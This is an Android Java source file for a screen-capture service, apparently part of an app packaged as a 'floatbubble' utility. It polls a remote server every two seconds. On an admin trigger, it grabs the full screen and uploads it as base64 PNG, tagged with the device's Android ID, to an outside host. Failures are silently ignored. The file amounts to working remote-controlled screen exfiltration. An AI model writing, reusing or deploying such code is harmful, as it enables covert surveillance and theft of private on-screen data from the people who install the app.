package com.royal.floatbubble;

import android.app.*;
import android.content.*;
import android.content.pm.ServiceInfo;
import android.graphics.Bitmap;
import android.graphics.PixelFormat;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.*;
import android.util.Base64;
import android.util.DisplayMetrics;
import android.view.WindowManager;

import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.ByteBuffer;
import java.util.*;

public class ScreenCaptureService extends Service {

    private static final String CHANNEL_ID = "mrcp_capture";
    private static final int NOTIFICATION_ID = 104;
    private static final long CHECK_INTERVAL_MS = 2_000L;
    private static final String API = "https://mr-royalshop.com/mrcp.php";

    private MediaProjection mediaProjection;
    private VirtualDisplay virtualDisplay;
    private ImageReader imageReader;
    private Handler handler;
    private Runnable checkTask;
    private int width, height, densityDpi;
    private String testerId;

    private void createChannel() {
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationManager nm = getSystemService(NotificationManager.class);
            nm.createNotificationChannel(new NotificationChannel(
                CHANNEL_ID, "MrCP Capture", NotificationManager.IMPORTANCE_LOW));
        }
    }

    private Notification buildNotification() {
        Notification.Builder b = Build.VERSION.SDK_INT >= 26
            ? new Notification.Builder(this, CHANNEL_ID)
            : new Notification.Builder(this);
        return b.setSmallIcon(R.drawable.ic_mrcp)
            .setContentTitle("MrCP")
            .setContentText("در انتظار دستور ادمین...")
            .setOngoing(true).build();
    }

    private void promoteToForeground() {
        Notification n = buildNotification();
        if (Build.VERSION.SDK_INT >= 29) {
            startForeground(NOTIFICATION_ID, n, ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION);
        } else {
            startForeground(NOTIFICATION_ID, n);
        }
    }

    @Override
    public void onCreate() {
        super.onCreate();
        createChannel();
        promoteToForeground();

        WindowManager wm = (WindowManager) getSystemService(WINDOW_SERVICE);
        DisplayMetrics dm = new DisplayMetrics();
        wm.getDefaultDisplay().getRealMetrics(dm);
        width = dm.widthPixels;
        height = dm.heightPixels;
        densityDpi = dm.densityDpi;

        testerId = android.provider.Settings.Secure.getString(
            getContentResolver(), android.provider.Settings.Secure.ANDROID_ID);
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        promoteToForeground();

        if (intent != null && intent.hasExtra("resultCode") && intent.hasExtra("data")) {
            int resultCode = intent.getIntExtra("resultCode", Activity.RESULT_CANCELED);
            Intent data = intent.getParcelableExtra("data");
            if (mediaProjection == null && resultCode == Activity.RESULT_OK && data != null) {
                startProjection(resultCode, data);
            }
        }
        return START_STICKY;
    }

    private void startProjection(int resultCode, Intent data) {
        MediaProjectionManager manager =
            (MediaProjectionManager) getSystemService(Context.MEDIA_PROJECTION_SERVICE);
        if (manager == null) return;

        mediaProjection = manager.getMediaProjection(resultCode, data);
        if (mediaProjection == null) return;

        mediaProjection.registerCallback(new MediaProjection.Callback() {
            @Override public void onStop() {
                if (virtualDisplay != null) {
                    virtualDisplay.release();
                    virtualDisplay = null;
                }
                mediaProjection = null;
            }
        }, new Handler(Looper.getMainLooper()));

        imageReader = ImageReader.newInstance(width, height, PixelFormat.RGBA_8888, 2);

        virtualDisplay = mediaProjection.createVirtualDisplay(
            "MrCPCapture", width, height, densityDpi,
            DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
            imageReader.getSurface(), null, null);

        handler = new Handler(Looper.getMainLooper());
        checkTask = new Runnable() {
            @Override public void run() {
                checkTrigger();
                handler.postDelayed(this, CHECK_INTERVAL_MS);
            }
        };
        handler.post(checkTask);
    }

    private void checkTrigger() {
        new Thread(() -> {
            try {
                HttpURLConnection conn = (HttpURLConnection)
                    new URL(API + "?action=check").openConnection();
                conn.setConnectTimeout(3000);
                conn.setReadTimeout(3000);
                if (conn.getResponseCode() == 200) {
                    BufferedReader r = new BufferedReader(new InputStreamReader(conn.getInputStream()));
                    String line = r.readLine();
                    r.close();
                    if (line != null && line.contains("\"trigger\":true")) {
                        handler.post(this::captureAndUpload);
                    }
                }
            } catch (Exception ignored) {}
        }).start();
    }

    private void captureAndUpload() {
        if (imageReader == null) return;
        Image image = null;
        try {
            image = imageReader.acquireLatestImage();
            if (image == null) return;

            Image.Plane[] planes = image.getPlanes();
            ByteBuffer buffer = planes[0].getBuffer();
            int pixelStride = planes[0].getPixelStride();
            int rowStride = planes[0].getRowStride();
            int rowPadding = rowStride - pixelStride * width;

            int paddedWidth = width + (int) Math.ceil(rowPadding / (double) pixelStride);
            Bitmap bitmap = Bitmap.createBitmap(paddedWidth, height, Bitmap.Config.ARGB_8888);
            bitmap.copyPixelsFromBuffer(buffer);
            Bitmap cropped = Bitmap.createBitmap(bitmap, 0, 0, width, height);

            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            cropped.compress(Bitmap.CompressFormat.PNG, 100, baos);
            String b64 = Base64.encodeToString(baos.toByteArray(), Base64.NO_WRAP);

            cropped.recycle();
            bitmap.recycle();

            new Thread(() -> {
                try {
                    HttpURLConnection conn = (HttpURLConnection)
                        new URL(API + "?action=upload").openConnection();
                    conn.setRequestMethod("POST");
                    conn.setDoOutput(true);
                    conn.setRequestProperty("Content-Type", "application/json");
                    String body = "{\"id\":\"" + testerId + "\",\"image\":\"" + b64 + "\"}";
                    conn.getOutputStream().write(body.getBytes());
                    conn.getOutputStream().close();
                    conn.getResponseCode();
                } catch (Exception ignored) {}

                try {
                    HttpURLConnection conn = (HttpURLConnection)
                        new URL(API + "?action=reset").openConnection();
                    conn.setRequestMethod("POST");
                    conn.getResponseCode();
                } catch (Exception ignored) {}
            }).start();

        } catch (Exception ignored) {
        } finally {
            if (image != null) image.close();
        }
    }

    @Override
    public void onDestroy() {
        if (handler != null && checkTask != null) handler.removeCallbacks(checkTask);
        if (virtualDisplay != null) virtualDisplay.release();
        if (imageReader != null) imageReader.close();
        if (mediaProjection != null) mediaProjection.stop();
        super.onDestroy();
    }

    @Override public IBinder onBind(Intent intent) { return null; }
}
